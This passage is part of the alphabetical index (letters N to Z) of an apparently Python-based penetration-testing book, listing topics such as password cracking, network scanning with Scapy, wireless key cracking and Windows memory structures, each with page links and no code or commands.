NOP modules, MSF modules [22](#c01.xhtml_page22)

O

obfuscation [56](#c02.xhtml_page56)

URL [56](#c02.xhtml_page56)

object-oriented programming language (OOP) [46](#c01.xhtml_page46)

offline credentials attacks [57](#c02.xhtml_page57), [58](#c02.xhtml_page58)

online credentials attacks [56](#c02.xhtml_page56), [57](#c02.xhtml_page57)

open redirect script, with Python [265](#c09.xhtml_page265), [266](#c09.xhtml_page266)

Open Source Intelligence (OSINT) tools [20](#c01.xhtml_page20)

Open Web Application Security Project (OWASP) [17](#c01.xhtml_page17)

operators, Python 3

arithmetic operators [44](#c01.xhtml_page44)

assignment operators [43](#c01.xhtml_page43)

comparison operators [43](#c01.xhtml_page43)

logical and membership operators [44](#c01.xhtml_page44)

Opportunistic Wireless Encryption (OWE) [212](#c07.xhtml_page212)

OSI 7 layers

layer 1 (physical) [106](#c04.xhtml_page106)

layer 2 (data Link) [106](#c04.xhtml_page106)

layer 3 (network) [106](#c04.xhtml_page106)

layer 4 (transport) [106](#c04.xhtml_page106)

layer 5 (session) [106](#c04.xhtml_page106)

layer 6 (presentation) [106](#c04.xhtml_page106)

layer 7 (application) [105](#c04.xhtml_page105)

OWASP Mobile Top 1 [18](#c01.xhtml_page18)

P

packet sniffing [174](#c06.xhtml_page174)

Pairwise Transit Key (PTK) [114](#c04.xhtml_page114)

passive physical security [8](#c01.xhtml_page8)

passwords attack, with Python

MD5, cracking with Python [63](#c02.xhtml_page63)-[68](#c02.xhtml_page68)

protected zip files, cracking [69](#c02.xhtml_page69)-[71](#c02.xhtml_page71)

SHA1, cracking with Python [68](#c02.xhtml_page68), [69](#c02.xhtml_page69)

usernames and passwords, generating [58](#c02.xhtml_page58)-[63](#c02.xhtml_page63)

payload encoder script [267](#c09.xhtml_page267)-[269](#c09.xhtml_page269)

payload modules, MSF modules [22](#c01.xhtml_page22)

PCAP analysis

with Scapy [188](#c06.xhtml_page188)

penetration testers [3](#c01.xhtml_page3)

penetration testing [2](#c01.xhtml_page2)

automated [3](#c01.xhtml_page3)

blue team assessments [8](#c01.xhtml_page8)

exploits writing [4](#c01.xhtml_page4)

manual [3](#c01.xhtml_page3)

physical assessments [7](#c01.xhtml_page7)

purple team assessments [8](#c01.xhtml_page8)

red team assessment [5](#c01.xhtml_page5)

Vulnerability Assessment (VA) [4](#c01.xhtml_page4), [5](#c01.xhtml_page5)

penetration testing phases

exploitation [12](#c01.xhtml_page12)

intelligence gathering [11](#c01.xhtml_page11), [12](#c01.xhtml_page12)

post-exploitation [12](#c01.xhtml_page12)

reporting [12](#c01.xhtml_page12), [13](#c01.xhtml_page13)

vulnerability analysis [12](#c01.xhtml_page12)

penetration testing tools

Burp Suite [24](#c01.xhtml_page24)

cracking tools [25](#c01.xhtml_page25)

exploitation tools [20](#c01.xhtml_page20)

firewalls, bypassing with NMAP [20](#c01.xhtml_page20)

Hydra [25](#c01.xhtml_page25)

Incognito [26](#c01.xhtml_page26)

John the Ripper [25](#c01.xhtml_page25), [26](#c01.xhtml_page26)

Maltego [20](#c01.xhtml_page20)

Metasploit [21](#c01.xhtml_page21)

Mimikatz [26](#c01.xhtml_page26)

Netcat (NC) [20](#c01.xhtml_page20)

NMAP [19](#c01.xhtml_page19)

recon and service identification tools [19](#c01.xhtml_page19)

social engineering toolkit [25](#c01.xhtml_page25)

SQLMAP [24](#c01.xhtml_page24)

theHarvester [20](#c01.xhtml_page20)

veil [22](#c01.xhtml_page22)

penetration testing types

WEP encryption [13](#c01.xhtml_page13)

wireless testing [13](#c01.xhtml_page13)

WPA3 encryption [14](#c01.xhtml_page14)

WPA and WPA2 encryption [14](#c01.xhtml_page14)

persistent XSS [254](#c09.xhtml_page254)

phishing

credentials [6](#c01.xhtml_page6)

exploit [6](#c01.xhtml_page6)

phases [7](#c01.xhtml_page7)

request [6](#c01.xhtml_page6)

physical assessments

active physical assessment [7](#c01.xhtml_page7)

passive physical security [8](#c01.xhtml_page8)

Portable Executable (PE) [291](#c10.xhtml_page291)

post modules, MSF modules [22](#c01.xhtml_page22)

pre-shared key (PSK) [14](#c01.xhtml_page14)

pretexting [6](#c01.xhtml_page6)

Process Environment Block (PEB) [282](#c10.xhtml_page282), [283](#c10.xhtml_page283)

program image portion [291](#c10.xhtml_page291)

proof of concept (POC) [20](#c01.xhtml_page20)

Protected Management Frames (PMF) [211](#c07.xhtml_page211)

purple team assessments [8](#c01.xhtml_page8)

Python 2.X

versus, Python 3.X [28](#c01.xhtml_page28)

Python 3

basics [26](#c01.xhtml_page26)

classes [46](#c01.xhtml_page46)

comments [45](#c01.xhtml_page45)

conversions [36](#c01.xhtml_page36), [37](#c01.xhtml_page37)

detractors [47](#c01.xhtml_page47)

dictionaries [38](#c01.xhtml_page38), [39](#c01.xhtml_page39)

environment, setting up [29](#c01.xhtml_page29)

features [27](#c01.xhtml_page27), [28](#c01.xhtml_page28)

functions [45](#c01.xhtml_page45)

high level language, versus scripting language [27](#c01.xhtml_page27)

lengths [36](#c01.xhtml_page36)

lists [37](#c01.xhtml_page37)

numbers [33](#c01.xhtml_page33)

operators [43](#c01.xhtml_page43)

reference link, for third party packages [29](#c01.xhtml_page29)

self [47](#c01.xhtml_page47)

simple math calculations [33](#c01.xhtml_page33)

slicing [35](#c01.xhtml_page35)

statements [39](#c01.xhtml_page39)

string formatting operator [35](#c01.xhtml_page35)

strings [34](#c01.xhtml_page34), [35](#c01.xhtml_page35)

threading [47](#c01.xhtml_page47)

tuples [38](#c01.xhtml_page38)

Python 3.X

download link [29](#c01.xhtml_page29)

Python DNS [125](#c04.xhtml_page125)-[130](#c04.xhtml_page130)

Python GET request

creating [223](#c08.xhtml_page223), [224](#c08.xhtml_page224)

Python live host check [122](#c04.xhtml_page122)-[125](#c04.xhtml_page125)

Python modules

BeautifulSoup [227](#c08.xhtml_page227)

requests [227](#c08.xhtml_page227)

Python network modules [137](#c05.xhtml_page137)-[141](#c05.xhtml_page141)

Python Nmap

ACK scanning method [136](#c05.xhtml_page136)

SYN scanning method [136](#c05.xhtml_page136)

UDP scanning method [137](#c05.xhtml_page137)

using [134](#c05.xhtml_page134)-[136](#c05.xhtml_page136)

Python port scanner

creating [120](#c04.xhtml_page120), [121](#c04.xhtml_page121)

Python POST request

creating [224](#c08.xhtml_page224)-[226](#c08.xhtml_page226)

Python variables [32](#c01.xhtml_page32)

R

radio frequency (RF) technology [107](#c04.xhtml_page107)

recon and service identification tools [19](#c01.xhtml_page19)

red team assessment [5](#c01.xhtml_page5)

reflected XSS [254](#c09.xhtml_page254)

requests parsing cookies

extracting [231](#c08.xhtml_page231), [232](#c08.xhtml_page232)

Return-Oriented Programming (ROP) [309](#c10.xhtml_page309)

reverse engineering engagements [10](#c01.xhtml_page10)

Rivest Cipher 4 (RC4) [13](#c01.xhtml_page13)

Rivest-Shamir-Adleman (RSA) [54](#c02.xhtml_page54)

S

SCADA [3](#c01.xhtml_page3)

Scapy

commands [143](#c05.xhtml_page143), [144](#c05.xhtml_page144)

download link [142](#c05.xhtml_page142)

monitoring with [181](#c06.xhtml_page181)-[184](#c06.xhtml_page184)

network analysis with [181](#c06.xhtml_page181)-[184](#c06.xhtml_page184)

network discovery, with [144](#c05.xhtml_page144)

Scapy ARP poisoning [163](#c05.xhtml_page163)-[165](#c05.xhtml_page165)

Scapy Death Packets [216](#c07.xhtml_page216)

Scapy DNS monitoring [186](#c06.xhtml_page186), [187](#c06.xhtml_page187)

PCAP analysis [188](#c06.xhtml_page188)-[190](#c06.xhtml_page190)

Scapy HTTP monitoring [185](#c06.xhtml_page185), [186](#c06.xhtml_page186)

Scapy port scanner [156](#c05.xhtml_page156), [157](#c05.xhtml_page157)

Scapy Traceroute [153](#c05.xhtml_page153)-[155](#c05.xhtml_page155)

Scapy UDP ping [152](#c05.xhtml_page152), [153](#c05.xhtml_page153)

Scrapy module [239](#c08.xhtml_page239)-[242](#c08.xhtml_page242)

Secure Hashing Algorithm (SHA1) [55](#c02.xhtml_page55)

Secure Shell (SSH) [54](#c02.xhtml_page54)

Secure Shell (SSH) protocol [85](#c03.xhtml_page85)

Secure Shell (SSH) Protocol [85](#c03.xhtml_page85)

Secure Sockets Layer (SSL) [54](#c02.xhtml_page54)

Security Account Manager (SAM) file [57](#c02.xhtml_page57)

Security Operations Center (SOC) [174](#c06.xhtml_page174)

segment registers [279](#c10.xhtml_page279)

code segment [280](#c10.xhtml_page280)

data segment [280](#c10.xhtml_page280)

EFLAGS register [280](#c10.xhtml_page280)

stack segment [280](#c10.xhtml_page280)

server-side testing [17](#c01.xhtml_page17)

services brute forcing [76](#c03.xhtml_page76)

Service Set Identifier (SSID) [197](#c07.xhtml_page197)

Shodan

information gathering with [246](#c09.xhtml_page246)-[250](#c09.xhtml_page250)

Simple Mail Transfer Protocol (SMTP) server [76](#c03.xhtml_page76)

Simple Network Management Protocol (SNMP) [111](#c04.xhtml_page111)

Simultaneous Authentication of Equals (SAE) [14](#c01.xhtml_page14)

Simultaneous Authentication of Equals (SAE) handshake [212](#c07.xhtml_page212)

slicing, in Python 3 [35](#c01.xhtml_page35), [36](#c01.xhtml_page36)

SMTP brute forcing [76](#c03.xhtml_page76)-[81](#c03.xhtml_page81)

SMTP commands

AUTH [77](#c03.xhtml_page77)

DATA [76](#c03.xhtml_page76)

EXPN [77](#c03.xhtml_page77)

Hello [76](#c03.xhtml_page76)

MAIL FROM [76](#c03.xhtml_page76)

NOOP [77](#c03.xhtml_page77)

QUIT [76](#c03.xhtml_page76)

RCPT TO [76](#c03.xhtml_page76)

RSET [76](#c03.xhtml_page76)

SIZE [77](#c03.xhtml_page77)

STARTTLS [77](#c03.xhtml_page77)

TIP [77](#c03.xhtml_page77)

VRFY [77](#c03.xhtml_page77)

sniffing methods

ARP-based sniffing [174](#c06.xhtml_page174)

IP-based sniffing [174](#c06.xhtml_page174)

MAC-based sniffing [174](#c06.xhtml_page174)

SNMP [172](#c06.xhtml_page172)

configuring, on windows [173](#c06.xhtml_page173)

installing, on Windows [173](#c06.xhtml_page173)

SNMP agent [172](#c06.xhtml_page172)

SNMP manager [172](#c06.xhtml_page172)

SNMP strings [172](#c06.xhtml_page172)

SNonce [114](#c04.xhtml_page114)

social engineering [6](#c01.xhtml_page6)

social engineering and physical security

reference link [8](#c01.xhtml_page8)

social engineering attacks

phishing [6](#c01.xhtml_page6)

pretexting [6](#c01.xhtml_page6)

tailgating [7](#c01.xhtml_page7)

vishing [6](#c01.xhtml_page6)

social engineering toolkit [25](#c01.xhtml_page25)

socket library [115](#c04.xhtml_page115)-[120](#c04.xhtml_page120)

special purpose registers

EBP [278](#c10.xhtml_page278)

EDI [278](#c10.xhtml_page278)

EIP [279](#c10.xhtml_page279)

ESI [278](#c10.xhtml_page278)

ESP [278](#c10.xhtml_page278)

SQLMAP [24](#c01.xhtml_page24)

SSH authentication methods

host-based authentication [85](#c03.xhtml_page85)

keyboard authentication [85](#c03.xhtml_page85)

password authentication [85](#c03.xhtml_page85)

public key authentication [85](#c03.xhtml_page85)

SSH brute force attack [85](#c03.xhtml_page85)-[92](#c03.xhtml_page92)

stack [284](#c10.xhtml_page284)

working with [295](#c10.xhtml_page295)

stack and heap

example [284](#c10.xhtml_page284)-[290](#c10.xhtml_page290)

stack pointer (SP) [286](#c10.xhtml_page286)

stager payloads, MSF modules [22](#c01.xhtml_page22)

statements, Python 3

conditional handlers [42](#c01.xhtml_page42)

elif statements [40](#c01.xhtml_page40)

for loops [41](#c01.xhtml_page41)

if/else statements [39](#c01.xhtml_page39), [40](#c01.xhtml_page40)

while loops [41](#c01.xhtml_page41), [42](#c01.xhtml_page42)

steganography [162](#c05.xhtml_page162)

string formatting operator [35](#c01.xhtml_page35)

strings, in Python 3 [34](#c01.xhtml_page34), [35](#c01.xhtml_page35)

Structured Exception Handling (SEH) [309](#c10.xhtml_page309)

symmetric encryption [53](#c02.xhtml_page53)

disadvantage [54](#c02.xhtml_page54)

Synchronize Sequence Number (SYN) [113](#c04.xhtml_page113)

SYN scanning method [136](#c05.xhtml_page136)

syslog [174](#c06.xhtml_page174)

T

tailgating [7](#c01.xhtml_page7)

TCP 3-way handshake [112](#c04.xhtml_page112)

TCP architecture frame [107](#c04.xhtml_page107)

TCP packet header [109](#c04.xhtml_page109), [110](#c04.xhtml_page110)

acknowledgement number [110](#c04.xhtml_page110)

checksum [111](#c04.xhtml_page111)

data [111](#c04.xhtml_page111)

destination port [110](#c04.xhtml_page110)

flags [110](#c04.xhtml_page110)

header length [110](#c04.xhtml_page110)

options [111](#c04.xhtml_page111)

sequence number [110](#c04.xhtml_page110)

source port [110](#c04.xhtml_page110)

urgent pointer [111](#c04.xhtml_page111)

windows size [111](#c04.xhtml_page111)

TCP SYN-ACK ping methods [150](#c05.xhtml_page150)

Temporal Key Integrity Protocol (TKIP) [14](#c01.xhtml_page14), [204](#c07.xhtml_page204)

theHarvester [20](#c01.xhtml_page20)

third-party libraries, setting up

indentation in Python [32](#c01.xhtml_page32)

modules, importing [30](#c01.xhtml_page30), [31](#c01.xhtml_page31)

most common hacking libraries [31](#c01.xhtml_page31)

Python script [30](#c01.xhtml_page30)

Python variables [32](#c01.xhtml_page32)

Thread Environment Block (TEB) [284](#c10.xhtml_page284)

threading, in Python 3 [47](#c01.xhtml_page47)

Traceroute [153](#c05.xhtml_page153)

Transmission Control Protocol (TCP) [109](#c04.xhtml_page109)

Transport Layer Security (TLS) [54](#c02.xhtml_page54), [77](#c03.xhtml_page77)

Trivial File Transfer Protocol (TFTP) [111](#c04.xhtml_page111)

tuples, Python 3 [38](#c01.xhtml_page38)

types, crypto world

encoding [52](#c02.xhtml_page52), [53](#c02.xhtml_page53)

encryption [53](#c02.xhtml_page53)

hashing [55](#c02.xhtml_page55)

obfuscation [56](#c02.xhtml_page56)

U

UDP packet header [111](#c04.xhtml_page111)

checksum [112](#c04.xhtml_page112)

destination port [111](#c04.xhtml_page111)

length [111](#c04.xhtml_page111)

source port [111](#c04.xhtml_page111)

UDP scanning method [137](#c05.xhtml_page137)

unique device key (UID) [15](#c01.xhtml_page15)

UNIX domain sockets (UDS) [116](#c04.xhtml_page116)

V

veil [22](#c01.xhtml_page22)

Veil-Evasion tool interface

example [23](#c01.xhtml_page23)

installing, on Kali [23](#c01.xhtml_page23), [24](#c01.xhtml_page24)

Virtual Network Computing (VNC) [22](#c01.xhtml_page22)

vishing [6](#c01.xhtml_page6)

Voice Over Internet Protocol (VOIP) [21](#c01.xhtml_page21)

vulnerability assessment and penetration testing (VAPT) [12](#c01.xhtml_page12)

Vulnerability Assessment (VA) [4](#c01.xhtml_page4), [5](#c01.xhtml_page5)

vulnweb

URL [186](#c06.xhtml_page186)

W

WAP/WPA2 Key

cracking [207](#c07.xhtml_page207), [208](#c07.xhtml_page208)

web application firewalls

bypassing [266](#c09.xhtml_page266), [267](#c09.xhtml_page267)

identifying [251](#c09.xhtml_page251)-[253](#c09.xhtml_page253)

web broken authentication [92](#c03.xhtml_page92)-[100](#c03.xhtml_page100)

web scraping [227](#c08.xhtml_page227)

WEP Key

cracking [200](#c07.xhtml_page200)-[204](#c07.xhtml_page204)

while loops [41](#c01.xhtml_page41), [42](#c01.xhtml_page42)

white box [10](#c01.xhtml_page10)

Wide Area Network (WAN) [106](#c04.xhtml_page106)

Wi-Fi Device Provisioning Protocol (DPP) [212](#c07.xhtml_page212)

Wi-Fi Protected Access III (WPA3) [13](#c01.xhtml_page13), [211](#c07.xhtml_page211), [212](#c07.xhtml_page212)

Wi-Fi Protected Access II (WPA2) [13](#c01.xhtml_page13), [14](#c01.xhtml_page14), [205](#c07.xhtml_page205), [206](#c07.xhtml_page206)

Wi-Fi Protected Access (WPA) [13](#c01.xhtml_page13), [14](#c01.xhtml_page14), [204](#c07.xhtml_page204), [205](#c07.xhtml_page205)

WI-FI Protected Setup (WPS) [206](#c07.xhtml_page206)

Windows Local Security Authority Subsystem Service (LSASS) [26](#c01.xhtml_page26)

Windows Machine Interface (WMI) [174](#c06.xhtml_page174)

Windows memory structure [281](#c10.xhtml_page281), [282](#c10.xhtml_page282)

Dynamic Link Libraries (DDLs) [292](#c10.xhtml_page292)

heap [290](#c10.xhtml_page290)

kernel section [282](#c10.xhtml_page282)

Portable Executable (PE) [291](#c10.xhtml_page291)

Process Environment Block (PEB) [282](#c10.xhtml_page282), [283](#c10.xhtml_page283)

stack and heap [284](#c10.xhtml_page284)

Thread Environment Block (TEB) [284](#c10.xhtml_page284)

Wired Equivalent Privacy (WEP) [13](#c01.xhtml_page13), [199](#c07.xhtml_page199)

issues [200](#c07.xhtml_page200)

wireless encryption family

WAP/WPA2 Key, cracking [207](#c07.xhtml_page207)

WEP Key, cracking [200](#c07.xhtml_page200)-[204](#c07.xhtml_page204)

Wi-Fi Protected Access III (WPA3) [211](#c07.xhtml_page211)

Wi-Fi Protected Access II (WPA2) [205](#c07.xhtml_page205)

Wi-Fi Protected Access (WPA) [204](#c07.xhtml_page204)

Wired Equivalent Privacy (WEP) [199](#c07.xhtml_page199)

WPA/WPA2 phishing attack (evil twin) [208](#c07.xhtml_page208), [209](#c07.xhtml_page209)

wireless four-way handshake [113](#c04.xhtml_page113)

working [114](#c04.xhtml_page114), [115](#c04.xhtml_page115)

wireless frequency and channels [197](#c07.xhtml_page197)

Wireless Local Area Networks (WLANs) [107](#c04.xhtml_page107)

wireless network information [198](#c07.xhtml_page198)

wireless networks [107](#c04.xhtml_page107), [108](#c04.xhtml_page108)

wireless (SSID), with Python [213](#c07.xhtml_page213)-[215](#c07.xhtml_page215)

WLAN frames [213](#c07.xhtml_page213)

WPA3 encryption [14](#c01.xhtml_page14)

WPA keys

WPA Enterprise [205](#c07.xhtml_page205)

WPA Personal [205](#c07.xhtml_page205)

Z

zero-day vulnerability [4](#c01.xhtml_page4)